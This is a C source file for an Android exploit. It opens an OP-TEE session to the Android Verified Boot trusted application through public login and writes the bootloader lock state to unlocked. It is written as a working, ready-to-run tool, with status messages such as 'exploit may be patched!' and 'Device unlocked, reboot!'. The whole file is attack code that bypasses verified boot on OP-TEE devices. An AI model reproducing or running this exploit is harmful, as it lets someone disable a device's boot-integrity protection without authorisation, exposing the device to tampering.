#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <linux/tee.h>
#include <sys/ioctl.h>
#include <sys/system_properties.h>
#include <unistd.h>

#define CALC_SIZE(x) x+4*sizeof(struct tee_ioctl_param)

/* Thanks OP-TEE ta_avb.h! */
const uint8_t uuid[16] = { 0x02,0x3f,0x8f,0x1a,0x29,0x2a,0x43,0x2b,0x8f,0xc4,0xde,0x84,0x71,0x35,0x80,0x67 };
#define TA_AVB_CMD_READ_LOCK_STATE	2
#define TA_AVB_CMD_WRITE_LOCK_STATE	3

static bool compare_props(const char* name, const char* val){
    char ret[PROP_VALUE_MAX] = {0};
    __system_property_get(name, ret);
    if(strcmp(ret, val) != 0){
        return false;
    }
    return true;
}

int main(int argc, char **argv){
    int retval = 0;
    if ((getuid() != 2000 || geteuid() != 2000) && (getuid() != 0 || geteuid() != 0)){
        fprintf(stderr, "This must be run from adb shell or as root\n");
        return -1;
    }
    if (!compare_props("ro.boot.verifiedbootstate", "green")) {
            fprintf(stderr, "Device is already unlocked!");
            return -2;
    }

    int fd = open("/dev/tee0", O_RDWR | O_CLOEXEC);
    if (fd < 0) {
        fprintf(stderr, "Failed to open /dev/tee0, exploit may be patched!");
        return -3;
    }

    /* Ensure this is OP-TEE */
    struct tee_ioctl_version_data version = {0};
    ioctl(fd, TEE_IOC_VERSION, &version);
    if(version.impl_id != TEE_IMPL_ID_OPTEE){
        fprintf(stderr, "Device isn't running OP-TEE, unlock won't work!");
        close(fd);
        return -4;
    }

    /* Authenticate to OP-TEE */
    size_t size = CALC_SIZE(sizeof(struct tee_ioctl_open_session_arg));
    struct tee_ioctl_open_session_arg *session = calloc(1, size);

    memcpy(session->uuid, uuid, sizeof(uuid));
    session->clnt_login = TEE_IOCTL_LOGIN_PUBLIC;
    session->num_params = 4;
    session->ret = UINT32_MAX;

    struct tee_ioctl_buf_data buffer = {.buf_ptr = (uintptr_t)session, .buf_len = size};
    int result = ioctl(fd, TEE_IOC_OPEN_SESSION, &buffer);
    if(result < 0 || session->ret != 0){
        fprintf(stderr, "Authentication to OP-TEE failed");
        free(session);
        close(fd);
        return -5;
    }

    size = CALC_SIZE(sizeof(struct tee_ioctl_invoke_arg));
    struct tee_ioctl_invoke_arg *invoke = calloc(1, size);

    /* Check current lock state */
    invoke->func = TA_AVB_CMD_READ_LOCK_STATE;
    invoke->session = session->session;
    invoke->num_params = 4;
    invoke->ret = UINT32_MAX;
    invoke->params[0].attr = 2;
    invoke->params[0].a = UINT32_MAX;
    struct tee_ioctl_buf_data buffer2 = {.buf_ptr = (uintptr_t)invoke, .buf_len = size};
    ioctl(fd, TEE_IOC_INVOKE, &buffer2);

    if(invoke->params[0].a != 1){
        fprintf(stderr, "Device is already unlocked!");
        goto cleanup;
    }

    /* Write new lock state */
    invoke->func = TA_AVB_CMD_WRITE_LOCK_STATE;
    invoke->session = session->session;
    invoke->num_params = 4;
    invoke->ret = UINT32_MAX;
    invoke->params[0].attr = 1;
    invoke->params[0].a = 0; /* Lock state */
    ioctl(fd, TEE_IOC_INVOKE, &buffer2);

    /* Verify unlock */
    invoke->func = TA_AVB_CMD_READ_LOCK_STATE;
    invoke->session = session->session;
    invoke->num_params = 4;
    invoke->ret = UINT32_MAX;
    invoke->params[0].attr = 2;
    invoke->params[0].a = UINT32_MAX;
    ioctl(fd, TEE_IOC_INVOKE, &buffer2);
    
    if(invoke->params[0].a == 0){
        fprintf(stdout, "Device unlocked, reboot! Factory reset required after unlock.");
        goto cleanup;
    } else {
        fprintf(stderr, "Device unlock failed!");
        retval = -6;
    }

cleanup:
    ; // Silly warnings :P
    /* End OP-TEE session */
    struct tee_ioctl_close_session_arg end = {.session=session->session};
    ioctl(fd, TEE_IOC_CLOSE_SESSION, &end);
    free(session);
    close(fd);
    return retval;
}